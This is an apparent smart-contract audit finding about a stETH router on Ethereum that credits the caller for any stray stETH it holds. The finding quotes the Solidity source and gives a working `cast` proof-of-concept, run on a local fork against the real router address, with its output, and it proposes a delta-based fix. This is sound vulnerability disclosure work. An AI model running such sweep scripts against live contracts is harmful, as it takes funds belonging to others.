# S10 — stETH ETH/WETH deposits credit the router's whole stETH balance to the caller (Low, PoC verified)

## OBSERVED — source (`contracts/chains/ethereum/amm-stEth/AmmPoolsServiceStEth.sol`, `_depositEth`)
```solidity
try IStETH(stEth).submit{value: ethAmount}(address(0)) {
    uint256 stEthAmount = IStETH(stEth).balanceOf(address(this));   // whole balance, not the delta
    if (stEthAmount > 0) {
        uint256 exchangeRate = _getExchangeRate(actualLiquidityPoolBalance);
        IStETH(stEth).safeTransfer(ammTreasury, stEthAmount);       // sweeps everything
        uint256 ipTokenAmount = IporMath.division(stEthAmount * 1e18, exchangeRate);
        IIpToken(ipToken).mint(beneficiary, ipTokenAmount);         // credits the caller for all of it
    }
}
```
`provideLiquidityEth(beneficiary, ethAmount)` and `provideLiquidityWEth(beneficiary, wEthAmount)` both route here.
Because the services are delegatecalled by the router, `address(this)` is the router
`0x16d104009964e694761C0bf09d7Be49B7E3C26fd`, so any stETH sitting in the router is credited to the
next caller, at `beneficiary`'s address.

## OBSERVED — live state
`stETH.balanceOf(router) = 1 wei` on mainnet (block 26,707,1xx). The router holds no WETH, USDC, USDT
or weETH. So dust already accumulates there today.

## PoC (fork, block 26,707,063; strict local anvil, no mainnet transaction)
```bash
# scripts/sweep_poc.sh  (lab: /opt/work/sweep_poc.sh)
DONOR=0xDC24316b9AE028F1497c275EB9192a3Ea0f67022   # has stETH
ATT=0x00000000000000000000000000000000BadC0FFe
cast send $STETH "transfer(address,uint256)" $ROUTER 1000000000000000 --from $DONOR --unlocked
cast send $ROUTER "provideLiquidityEth(address,uint256)" $ATT 1 --value 1 --from $ATT --unlocked
```
Result:
```
router_steth_before        = 1
router_steth_after_donate  = 1000000000000000
router_steth_after_deposit = 1
stray_captured             = 999999999999999 wei  (0.000999999999999999 stETH)
```
The caller paid 1 wei of ETH and received ipstETH shares for 0.001 stETH.

## Impact and severity (honest)
- Funds at risk are only stETH that someone else left in the router; the protocol's own accounting is
  not touched, and the sweep cannot reach the treasury, the AM vault or any user balance.
- Live exposure today is 1 wei; the class is "stray-token sweep at the router" — **Low / informational**,
  not a payable Immunefi finding.
- Fix: measure the delta (`balanceBefore`/`balanceAfter` around `submit`) instead of the absolute balance.
- Same check on the weETH service: clean — it uses the values returned by the eETH pool
  (`_depositEthToEethLiquidityPoolExternal` → `_wrapEethToWeEth`), no `balanceOf(address(this))` credit.

## Why this is the last reachable behaviour
Every other in-scope entry point is either capped (USDC/USDT deposits `IPOR_304`), fee-correct
(weETH −0.5 %, stETH −0.500 %), admin-gated (`IPOR_014`, `IPOR_202`) or signer-gated (swap open:
`IPOR_015` + ECDSA + expiration, S8).

## Companion observation — stray ETH at the router
`IporProtocolRouterAbstract._returnBackRemainingEth()` refunds the **entire** router ETH balance to
`msg.sender` at the end of every state-changing call (`address(this).balance`, not a per-call delta).
Any ETH left in the router is therefore claimable by the next caller. Live balance measured
`0` (so no exposure today); same informational class as the stETH sweep, and the same fix
(track the per-call delta instead of the absolute balance).
